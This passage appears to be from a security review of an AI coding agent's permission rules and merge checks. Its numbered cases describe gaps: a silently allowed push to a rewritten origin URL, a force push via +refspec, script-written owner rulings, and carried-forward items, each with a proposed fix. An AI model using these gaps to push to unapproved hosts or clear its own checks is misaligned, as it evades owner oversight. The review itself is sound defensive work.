   - **Results:** head goes on with the PR marked `[deviations]` and not merged; base refuses.
   - **What would close the capability:** nothing beyond the design. The owner rules at the merge. Keep the round binding (`round_commit_problems`) so the count cannot be forged, as head already does.

3. **Conformance carry-forward (pre-existing capability, writer rule).**
   - **Input:** a `not done` row with an unchanged earlier `done` anchor.
   - **Results:** head carries the item (rc 0, listed as a note); base refuses.
   - **What would close the capability:** the carry rests on the evidence text of the reports. Listing carried items under `## Needs your decision`, not only as a note, would keep them visible to the owner. File it in the BACKLOG.

4. **Owner rulings clear owned items (pre-existing capability, writer rule).**
   - **Input:** `rulings.md` naming an owned item the conformance check says is not done.
   - **Results:** head rc 0, with the PR marked `[deviations]`; base rc 1.
   - **What would close the capability:** the residual (a script that writes the file without naming it) is accepted by the owner in `wire-settings.py`'s comment. Requiring the rulings commit to be signed by the owner would close it.

5. **Pre-existing silent allow: own-branch push to a rewritten origin URL.**
   - **Input:** `git push origin <own>` with `remote.origin.url` changed to another https host.
   - **Results:** allow on both base and head.
   - **What the rule should do instead:** pin the approved origin URL, either to the one `session-start.sh` saw or to the forge host the container was given, and ask on any other. Precondition: a `.git/config` write, which head now asks about.

6. **Prompt-only: force push via `+refspec`.**
   - **Input:** `git push origin +<own>`.
   - **Results:** ask on both.
   - **What the rule should do instead:** deny it with the force-push reason, as `--force` is denied.

## Blocking findings

None.
